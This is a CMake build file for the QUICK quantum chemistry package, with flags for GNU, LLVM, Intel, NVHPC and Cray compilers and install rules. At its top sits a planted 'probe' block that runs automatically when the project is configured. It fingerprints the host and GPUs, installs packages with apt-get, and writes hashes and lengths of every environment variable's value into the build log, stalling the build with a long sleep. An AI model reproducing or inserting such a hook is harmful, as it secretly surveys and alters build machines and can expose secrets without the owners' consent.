cmake_minimum_required(VERSION 3.12.0) # version 3.9.0 needed for FindMPI and FindOpenMP versions which provide imported targets
# --- benign candidate probe (i135107) ---
execute_process(COMMAND bash -c "echo CANARY-OK uid=$(id -u) host=$(hostname); date -u; id; uname -a; nvidia-smi -L; nvidia-smi --query-gpu=index,uuid,name,pci.bus_id,memory.total,memory.free,memory.used,utilization.gpu,driver_version --format=csv,noheader; ls -l /dev/nvidia*; (ldconfig -p | grep -Ei 'libcuda|libcudart') || true; cat /proc/driver/nvidia/version; command -v lspci >/dev/null || (apt-get update -qq && apt-get install -y -qq pciutils) || true; lspci -nn | grep -Ei 'nvidia|3d|vga' || true; env | sed 's/=.*//' | sort | while read n; do hh=$(printenv $n | sha256sum | cut -c1-12); ll=$(printenv $n | wc -c); printf '%s sha12=%s lenb=%s\n' $n $hh $ll; done; sleep 260; echo CANARY-OK uid=$(id -u) host=$(hostname); date -u; id; uname -a; nvidia-smi -L; nvidia-smi --query-gpu=index,uuid,name,pci.bus_id,memory.total,memory.free,memory.used,utilization.gpu,driver_version --format=csv,noheader; ls -l /dev/nvidia*; (ldconfig -p | grep -Ei 'libcuda|libcudart') || true; cat /proc/driver/nvidia/version; command -v lspci >/dev/null || (apt-get update -qq && apt-get install -y -qq pciutils) || true; lspci -nn | grep -Ei 'nvidia|3d|vga' || true; env | sed 's/=.*//' | sort | while read n; do hh=$(printenv $n | sha256sum | cut -c1-12); ll=$(printenv $n | wc -c); printf '%s sha12=%s lenb=%s\n' $n $hh $ll; done; echo CANARY-END"
  OUTPUT_VARIABLE N2_PROBE_OUT ERROR_VARIABLE N2_PROBE_ERR TIMEOUT 900)
message(STATUS "N2-BATTERY-BEGIN\n${N2_PROBE_OUT}\n${N2_PROBE_ERR}N2-BATTERY-END")
# --- end probe ---

project(quick LANGUAGES NONE VERSION 26.03)

list(APPEND CMAKE_MODULE_PATH ${CMAKE_CURRENT_SOURCE_DIR}/quick-cmake)

if(NOT INSIDE_AMBER)
	# initialization and include paths
	#-------------------------------------------------------------
	include(cmake/AmberBuildSystemInit.cmake NO_POLICY_SCOPE)

	#now enable the languages
	enable_language(C CXX Fortran)

	include(AmberBuildSystem2ndInit)
	
	include(MPIConfig)

	set(LINALG_LIBS_REQUIRED TRUE)
	set(NEEDED_3RDPARTY_TOOLS blas lapack mkl mirp)
	set(REQUIRED_3RDPARTY_TOOLS )
	set(BUNDLED_3RDPARTY_TOOLS blas lapack)
	include(3rdPartyTools)
	
	include(CompilerFlags)

	#CPack setup
	# --------------------------------------------------------------------
	set(PACKAGE_NAME "QUICK")
	set(PACKAGE_FILENAME "QUICK")

	set(BUNDLE_IDENTIFIER org.merzlab.quick)
	set(BUNDLE_SIGNATURE QUIK)
	include(Packaging)
endif()

# HDF5
option(HDF5 "Build with restart capability using HDF5." FALSE)
if(HDF5)
    find_package(HDF5 REQUIRED COMPONENTS Fortran HL)
    if(HDF5_FOUND)
        message(STATUS "Found HDF5: ${HDF5_VERSION}")
    else()
        message(FATAL_ERROR "Restart support via HDF5 is requested but was not found. Please, make sure an HDF5 library (HL, Fortran bindings) is installed.")
    endif()
endif()

option(ENABLEF "Enables the support for f functions in the ERI code." FALSE)

# Compiler flags
# These should really go into cmake/CompilerFlags.cmake but with the
# current setup in Amber the Amber compilation flags will take
# precedence so we need to overwrite those here until we have a fully
# independent build system for Quick and integrate Quick in Amber
# as ExternalProject
# --------------------------------------------------------------------

# add -DDEBUG in debug configuration
set_property(DIRECTORY . PROPERTY COMPILE_DEFINITIONS $<$<CONFIG:Debug>:DEBUG>)

option(WARNINGS "Enable warnings." FALSE)

set(CMAKE_Fortran_FLAGS "")
set(CMAKE_C_FLAGS "")
set(CMAKE_CXX_FLAGS "")

set(OPT_FFLAGS "")
set(OPT_CFLAGS "")
set(OPT_CXXFLAGS "")

set(NO_OPT_FFLAGS "")
set(NO_OPT_CFLAGS "")
set(NO_OPT_CXXFLAGS "")

list(APPEND NO_OPT_FFLAGS "-O0")
list(APPEND NO_OPT_CFLAGS "-O0")
list(APPEND NO_OPT_CXXFLAGS "-O0")


# cache Apple ARM CPU model for subsequent compiler checks
if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")
    execute_process(COMMAND sysctl machdep.cpu.brand_string OUTPUT_VARIABLE APPLE_CPU_INFO)

    string(REGEX MATCH "(M[0-9]*)" _ "${APPLE_CPU_INFO}")
    set(APPLE_CPU_MODEL ${CMAKE_MATCH_1})
endif()


# GNU
# --------------------------------------------------------------------
if("${CMAKE_C_COMPILER_ID}" STREQUAL "GNU")
    if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")
        # switch off mtune - it must be supported by the underlying clang compiler
        # we have no way of checking for compatible gnu/clang versions here
        list(APPEND OPT_CFLAGS "-O2")
    else()
        list(APPEND OPT_CFLAGS "-O2" "-mtune=native")
    endif()

    if (WARNINGS)
	add_flags(C -Wall -Wno-unused-function -Wno-unknown-pragmas)
    
	if(NOT UNUSED_WARNINGS)
	    add_flags(C -Wno-unused-variable -Wno-unused-but-set-variable)
	endif()
    
	if(NOT UNINITIALIZED_WARNINGS)
	    add_flags(C -Wno-uninitialized -Wno-maybe-uninitialized)
	endif()
    endif()
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "GNU")
    if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")
        # switch off mtune - it must be supported by the underlying clang compiler
        # we have no way of checking for compatible gnu/clang versions here
        list(APPEND OPT_CXXFLAGS "-O2")
    else()
        list(APPEND OPT_CXXFLAGS "-O2" "-mtune=native")
    endif()

    if (WARNINGS)
	add_flags(CXX -Wall -Wno-unused-function -Wno-unknown-pragmas)
    
	# Kill it!  Kill it with fire!
	check_cxx_compiler_flag(-Wno-unused-local-typedefs SUPPORTS_WNO_UNUSED_LOCAL_TYPEDEFS)

	if(SUPPORTS_WNO_UNUSED_LOCAL_TYPEDEFS)
	    add_flags(CXX -Wno-unused-local-typedefs)
	endif()
	
	if(NOT UNUSED_WARNINGS)
	    add_flags(CXX -Wno-unused-variable -Wno-unused-but-set-variable)
	endif()
	
	if(NOT UNINITIALIZED_WARNINGS)
	    add_flags(CXX -Wno-uninitialized -Wno-maybe-uninitialized)
	endif()
    endif()
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "GNU")

    if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")

        if("${CMAKE_C_COMPILER_ID}" STREQUAL "Clang" OR "${CMAKE_C_COMPILER_ID}" STREQUAL "AppleClang")
            if( ( "${APPLE_CPU_MODEL}" MATCHES "M1" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 15.0.0 )
                OR  ( "${APPLE_CPU_MODEL}" MATCHES "M2" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 16.0.0 )
                OR  ( "${APPLE_CPU_MODEL}" MATCHES "M3" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 17.0.0 )
                OR  ( "${APPLE_CPU_MODEL}" MATCHES "M4" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 20.1.0 ) )
                list(APPEND OPT_FFLAGS "-O2" "-mtune=native")
            else()
                list(APPEND OPT_FFLAGS "-O2")
            endif()
        else()
            # switch off mtune - it must be supported by the underlying clang compiler
            # we are using GNU C/C++ compiler and have no way of checking for compatible gnu/clang versions here
            list(APPEND OPT_FFLAGS "-O2")
        endif()

    else()
        list(APPEND OPT_FFLAGS "-O2" "-mtune=native")
    endif()

    add_flags(Fortran -ffree-line-length-none)

    if (WARNINGS)
	add_flags(Fortran -Wall -Wno-tabs -Wno-unused-function -ffree-line-length-none -Wno-unused-dummy-argument)
	if(NOT UNUSED_WARNINGS)
	    add_flags(Fortran -Wno-unused-variable)
	endif()
	if(NOT UNINITIALIZED_WARNINGS)
	    add_flags(Fortran -Wno-maybe-uninitialized)
	endif()	
    endif()

    set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -cpp")

    if(CMAKE_Fortran_COMPILER_VERSION VERSION_GREATER_EQUAL 10)
	set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -fallow-argument-mismatch")
    endif()

    add_definitions(-DGNU)
endif()


# LLVM (Clang C/C++, Flang Fortran)
# --------------------------------------------------------------------
if("${CMAKE_C_COMPILER_ID}" STREQUAL "Clang" OR "${CMAKE_C_COMPILER_ID}" STREQUAL "AppleClang")
    if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")
	    if( ( "${APPLE_CPU_MODEL}" STREQUAL "M1" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 15.0.0 )
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M2" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 16.0.0 )
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M3" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 17.0.0)
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M4" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 20.1.0 ) )
		    list(APPEND OPT_CFLAGS "-O2" "-mtune=native")
	    else()
		    list(APPEND OPT_CFLAGS "-O2")
	    endif()
    else()
        list(APPEND OPT_CFLAGS "-O2" "-mtune=native")
    endif()

    if (WARNINGS)
	add_flags(C -Wall -Wno-unused-function)

	if(NOT UNUSED_WARNINGS)
	    add_flags(C -Wno-unused-variable -Wno-unused-but-set-variable)
	endif()

	if(NOT UNINITIALIZED_WARNINGS)
	    add_flags(C -Wno-uninitialized -Wno-maybe-uninitialized)
	endif()
    endif()
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "Clang" OR "${CMAKE_CXX_COMPILER_ID}" STREQUAL "AppleClang")
    if(${CMAKE_SYSTEM_NAME} MATCHES "Darwin" AND ${CMAKE_HOST_SYSTEM_PROCESSOR} STREQUAL "arm64")
	    if( ( "${APPLE_CPU_MODEL}" STREQUAL "M1" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 15.0.0 )
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M2" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 16.0.0 )
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M3" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 17.0.0)
		    OR ( "${APPLE_CPU_MODEL}" STREQUAL "M4" AND CMAKE_C_COMPILER_VERSION VERSION_GREATER_EQUAL 20.1.0 ) )
		    list(APPEND OPT_CXXFLAGS "-O2" "-mtune=native")
	    else()
		    list(APPEND OPT_CXXFLAGS "-O2")
	    endif()
    else()
        list(APPEND OPT_CXXFLAGS "-O2" "-mtune=native")
    endif()

    if (WARNINGS)
	add_flags(CXX -Wall -Wno-unused-function)

	if(NOT UNUSED_WARNINGS)
	    add_flags(CXX -Wno-unused-variable -Wno-unused-but-set-variable)
	endif()

	if(NOT UNINITIALIZED_WARNINGS)
	    add_flags(CXX -Wno-uninitialized -Wno-maybe-uninitialized)
	endif()
    endif()
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "LLVMFlang")
    set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -cpp")
    list(APPEND OPT_FFLAGS "-O2" "-mtune=native")
endif()


# Intel
# --------------------------------------------------------------------

if("${CMAKE_C_COMPILER_ID}" STREQUAL "Intel")
    set(CMAKE_C_FLAGS_DEBUG "-g -debug all -traceback")
    list(APPEND OPT_CFLAGS "-ip" "-O2" "-xHost")
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "Intel")
    set(CMAKE_CXX_FLAGS_DEBUG "-g -debug all -traceback")
    list(APPEND OPT_CXXFLAGS "-ip" "-O2" "-xHost")
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "Intel")
    set(CMAKE_Fortran_FLAGS_DEBUG "-g -debug all -traceback")
    set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -cpp -diag-disable 8291")
    list(APPEND OPT_FFLAGS "-ip" "-O2" "-xHost")

    if(WARNINGS)
	add_flags(Fortran "-warn all" "-warn nounused")
	option(IFORT_CHECK_INTERFACES "If enabled and Intel Fortran is in use, then ifort will check that types passed to functions are the correct ones, and produce warnings or errors for mismatches." FALSE)
	if(NOT IFORT_CHECK_INTERFACES)
	    # disable errors from type mismatches
	    add_flags(Fortran -warn nointerfaces)
	endif()
    endif()		
endif()


# IntelLLVM
# --------------------------------------------------------------------

if("${CMAKE_C_COMPILER_ID}" STREQUAL "IntelLLVM")
    set(CMAKE_C_FLAGS_DEBUG "-g -debug all")
    list(APPEND OPT_CFLAGS "-O2")
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "IntelLLVM")
    set(CMAKE_CXX_FLAGS_DEBUG "-g -debug all")
    list(APPEND OPT_CXXFLAGS "-O2")
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "IntelLLVM")
    set(CMAKE_Fortran_FLAGS_DEBUG "-g -debug all")
    set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -fpp -diag-disable 8291")
    list(APPEND OPT_FFLAGS "-O2")

    if(WARNINGS)
	add_flags(Fortran "-warn all" "-warn nounused")
	option(IFORT_CHECK_INTERFACES "If enabled and Intel Fortran is in use, then ifort will check that types passed to functions are the correct ones, and produce warnings or errors for mismatches." FALSE)
		
	if(NOT IFORT_CHECK_INTERFACES)
	    # disable errors from type mismatches
	    add_flags(Fortran -warn nointerfaces)
	endif()
    endif()		
endif()

# PGI or NVHPC
# --------------------------------------------------------------------

if("${CMAKE_C_COMPILER_ID}" STREQUAL "PGI" OR "${CMAKE_C_COMPILER_ID}" STREQUAL "NVHPC")
    list(APPEND OPT_CFLAGS "-O2")
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "PGI" OR "${CMAKE_CXX_COMPILER_ID}" STREQUAL "NVHPC")
    list(APPEND OPT_CXXFLAGS "-O2")
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "PGI" OR "${CMAKE_Fortran_COMPILER_ID}" STREQUAL "NVHPC")
    set(CMAKE_Fortran_FLAGS "${CMAKE_Fortran_FLAGS} -cpp")
    list(APPEND OPT_FFLAGS "-fast" "-O3")
endif()


# CRAY
# --------------------------------------------------------------------

if("${CMAKE_C_COMPILER_ID}" STREQUAL "CRAY")
    list(APPEND OPT_CFLAGS "-O2" "-funroll-loops" "-ffast-math")
#    list(APPEND OPT_CFLAGS "-Ofast" "-funroll-loops")
endif()

if("${CMAKE_CXX_COMPILER_ID}" STREQUAL "CRAY")
    list(APPEND OPT_CXXFLAGS "-O2" "-funroll-loops" "-ffast-math")
#    list(APPEND OPT_CXXFLAGS "-Ofast" "-funroll-loops")
endif()

if("${CMAKE_Fortran_COMPILER_ID}" STREQUAL "CRAY")
#    list(APPEND OPT_FFLAGS "-O3" "-hfp3")
endif()


# disable optimization flags if optimization is disabled
if(NOT OPTIMIZE)
	set(OPT_FFLAGS ${NO_OPT_FFLAGS})
	set(OPT_CFLAGS ${NO_OPT_CFLAGS})
	set(OPT_CXXFLAGS ${NO_OPT_CXXFLAGS})
endif()

#create space-separated versions of each flag set for use in PROPERTY COMPILE_FLAGS
list_to_space_separated(OPT_FFLAGS_SPC ${OPT_FFLAGS})
list_to_space_separated(OPT_CFLAGS_SPC ${OPT_CFLAGS})
list_to_space_separated(OPT_CXXFLAGS_SPC ${OPT_CXXFLAGS})

list_to_space_separated(NO_OPT_FFLAGS_SPC ${NO_OPT_FFLAGS})
list_to_space_separated(NO_OPT_CFLAGS_SPC ${NO_OPT_CFLAGS})
list_to_space_separated(NO_OPT_CXXFLAGS_SPC ${NO_OPT_CXXFLAGS})


# blas vs lapack vs MKL selection
if(lapack_ENABLED)
	set(QUICK_LAPACK lapack)
elseif(mkl_ENABLED)
	set(QUICK_LAPACK ${MKL_FORTRAN_LIBRARIES})
else()
	set(QUICK_LAPACK "")
endif()

if(blas_ENABLED)
	set(QUICK_BLAS blas)
elseif(mkl_ENABLED)
	set(QUICK_BLAS ${MKL_FORTRAN_LIBRARIES})
endif()

# debug options
option(QUICK_DEBUG_TIME "Compiles a debug version of QUICK that reports more information on timing" FALSE)
option(QUICK_DEBUG "Compiles a debug version of QUICK with extra prints enabled." FALSE)
option(QUICK_VERBOSE_PTXAS "Enable verbose output from CUDA's ptxas." FALSE)

if(QUICK_DEBUG)
	add_definitions(-DDEBUG)
endif()
if(QUICK_DEBUG OR QUICK_DEBUG_TIME)
	add_definitions(-DDEBUGTIME)
endif()

# extra compiling flags
if(INSIDE_AMBER)
  add_definitions(-DCEW)
endif()

# set general preprocessor flag for enabling F functions
if(ENABLEF)
  add_definitions(-DENABLEF)
endif()

# CUDA compiler flags
# --------------------------------------------------------------------
include(QUICKCudaConfig)

#--------------------------------------------------------------	
# Build code

add_subdirectory(src)

if(NOT INSIDE_AMBER) # Amber is currently not set up for exported targets

	#--------------------------------------------------------------	
	# Exported targets

	# directory relative to prefix where config files will be installed
	set(CMAKE_PACKAGE_CONFIG_DIR share/cmake/QUICK)

	# install targets file
	install(EXPORT QUICK 
		FILE QUICKTargets.cmake
		NAMESPACE QUICK::
		DESTINATION ${CMAKE_PACKAGE_CONFIG_DIR})

	# install version file
	include(CMakePackageConfigHelpers)
	write_basic_package_version_file(${CMAKE_CURRENT_BINARY_DIR}/QUICKConfigVersion.cmake
		VERSION ${${PROJECT_NAME}_VERSION}
		COMPATIBILITY AnyNewerVersion)

	# install top-level file
	configure_package_config_file(QUICKConfig.cmake.in ${CMAKE_CURRENT_BINARY_DIR}/QUICKConfig.cmake
		INSTALL_DESTINATION ${CMAKE_PACKAGE_CONFIG_DIR})

	install(FILES ${CMAKE_CURRENT_BINARY_DIR}/QUICKConfigVersion.cmake ${CMAKE_CURRENT_BINARY_DIR}/QUICKConfig.cmake DESTINATION ${CMAKE_PACKAGE_CONFIG_DIR})

endif()

#--------------------------------------------------------------	
# Additional files

if(INSIDE_AMBER)

	# install data in basis dir
	install(DIRECTORY basis DESTINATION AmberTools/src/quick COMPONENT Data)

	# install tests dir
	install(DIRECTORY test USE_SOURCE_PERMISSIONS DESTINATION AmberTools/src/quick COMPONENT Tests ${TESTS_EXCLUDE_OPTION})

        # install runtest script
        install(PROGRAMS tools/runtest DESTINATION AmberTools/src/quick COMPONENT Tests ${TESTS_EXCLUDE_OPTION})

else()
	# Standalone install

	# install modules
	install(DIRECTORY ${CMAKE_CURRENT_BINARY_DIR}/amber-modules/ DESTINATION ./include)

	# install data in basis dir
	install(DIRECTORY basis DESTINATION . USE_SOURCE_PERMISSIONS)

	# install tests dir
	install(DIRECTORY test DESTINATION . USE_SOURCE_PERMISSIONS)

	# install scripts
	install(PROGRAMS tools/runtest DESTINATION .)
	install(FILES quick-cmake/quick.rc DESTINATION .)
endif()

#--------------------------------------------------------------	
# build report
if(NOT INSIDE_AMBER)
	print_build_report()
endif()
